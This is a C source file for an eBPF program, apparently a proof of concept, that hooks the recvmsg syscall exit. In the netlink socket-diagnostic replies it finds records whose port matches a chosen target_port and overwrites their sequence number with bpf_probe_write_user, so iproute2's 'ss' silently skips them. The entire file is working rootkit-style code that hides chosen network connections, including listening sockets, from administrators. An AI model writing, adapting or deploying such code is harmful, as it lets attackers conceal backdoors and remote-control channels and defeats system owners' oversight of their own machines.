// SPDX-License-Identifier: GPL-2.0
// Hook: raw_tracepoint/sys_exit. Zeroes nlmsg_seq of SOCK_DIAG_BY_FAMILY
// records whose sport/dport matches the PoC's own port, so iproute2's
// rtnl_dump_filter_l takes the skip_it path. x86_64 only; no CO-RE/BTF,
// all structures are hand-defined UAPI layouts.

#include <linux/types.h>
#include <bpf/bpf_helpers.h>

char LICENSE[] SEC("license") = "GPL";

#define __NR_recvmsg 47 /* x86_64 */

struct pt_regs {
	unsigned long r15, r14, r13, r12, bp, bx;
	unsigned long r11, r10, r9, r8, ax, cx, dx, si, di;
	unsigned long orig_ax, ip, cs, flags, sp, ss;
};

struct bpf_raw_tracepoint_args {
	__u64 args[0];
};

struct user_msghdr {
	void *msg_name;		/* 0  */
	int msg_namelen;	/* 8  */
	int __pad;		/* 12 */
	struct iovec *msg_iov;	/* 16 */
	__u64 msg_iovlen;	/* 24 */
};

struct iovec {
	void *iov_base;		/* 0 */
	__u64 iov_len;		/* 8 */
};

struct nlmsghdr {
	__u32 nlmsg_len;	/* 0 */
	__u16 nlmsg_type;	/* 4 */
	__u16 nlmsg_flags;	/* 6 */
	__u32 nlmsg_seq;	/* 8 */
	__u32 nlmsg_pid;	/* 12 */
};

#define NLMSG_ALIGN(len)	(((len) + 3) & ~3)
#define SOCK_DIAG_BY_FAMILY	20
/* inet_diag_msg.idiag_sport / idiag_dport sit at payload+4 / payload+6,
 * payload starts right after the 16-byte nlmsghdr. */
#define SPORT_OFF		(16 + 4)
#define DPORT_OFF		(16 + 6)
#define SEQ_OFF			8
#define MAX_RECORDS		32 /* verifier bound */
#define MAX_DUMP_LEN		(64 * 1024)

/* Set by userspace before load; requires kernel >= 5.2 (rodata remap). */
const volatile __be16 target_port;

SEC("raw_tracepoint/sys_exit")
int sys_exit_recvmsg(struct bpf_raw_tracepoint_args *ctx)
{
	struct pt_regs *regs = (struct pt_regs *)ctx->args[0];
	long ret = (long)ctx->args[1];
	unsigned long nr, msg_ptr;
	struct user_msghdr *msg;
	struct iovec *iov;
	char *base;
	__u64 iov_cnt, buf_len, len;
	__u32 off = 0;
	int i;

	/* sys_exit fires on every syscall; nr filter is correctness, not
	 * an optional optimization. */
	bpf_probe_read_kernel(&nr, sizeof(nr), &regs->orig_ax);
	if (nr != __NR_recvmsg)
		return 0;
	if (ret <= 0)
		return 0;

	/* recvmsg(fd, msg, flags): rsi is msg, rdx is flags — the buffer
	 * is reached via msg->msg_iov->iov_base, two user reads. */
	bpf_probe_read_kernel(&msg_ptr, sizeof(msg_ptr), &regs->si);
	msg = (struct user_msghdr *)msg_ptr;

	/* ss issues single-iov recvmsg; multi-iov is out of PoC scope. */
	bpf_probe_read_user(&iov_cnt, sizeof(iov_cnt), &msg->msg_iovlen);
	if (iov_cnt != 1)
		return 0;

	bpf_probe_read_user(&iov, sizeof(iov), &msg->msg_iov);
	bpf_probe_read_user(&base, sizeof(base), &iov->iov_base);
	bpf_probe_read_user(&buf_len, sizeof(buf_len), &iov->iov_len);

	len = ret;
	if (len > buf_len)
		len = buf_len;
	if (len > MAX_DUMP_LEN)
		len = MAX_DUMP_LEN;

	for (i = 0; i < MAX_RECORDS; i++) {
		struct nlmsghdr h;

		if (off + sizeof(h) > len)
			break;
		bpf_probe_read_user(&h, sizeof(h), base + off);
		if (h.nlmsg_len < sizeof(h) || off + h.nlmsg_len > len)
			break;

		/* Only data records; NLMSG_DONE/NLMSG_ERROR are handled
		 * differently and must not be touched. */
		if (h.nlmsg_type == SOCK_DIAG_BY_FAMILY) {
			__be16 sport, dport;

			bpf_probe_read_user(&sport, sizeof(sport),
					    base + off + SPORT_OFF);
			bpf_probe_read_user(&dport, sizeof(dport),
					    base + off + DPORT_OFF);
			/* Both ends compared: LISTEN records match too,
			 * so `ss -tln` comes out clean as a bonus. */
			if (sport == target_port || dport == target_port) {
				__u32 zero = 0;

				/* Flip seq only; nlmsg_len stays intact.
				 * Any value != rth->dump works, 0 is fine.
				 * Kernel taint from probe_write_user is
				 * expected, see README. */
				bpf_probe_write_user(base + off + SEQ_OFF,
						     &zero, sizeof(zero));
			}
		}
		off += NLMSG_ALIGN(h.nlmsg_len);
	}
	return 0;
}
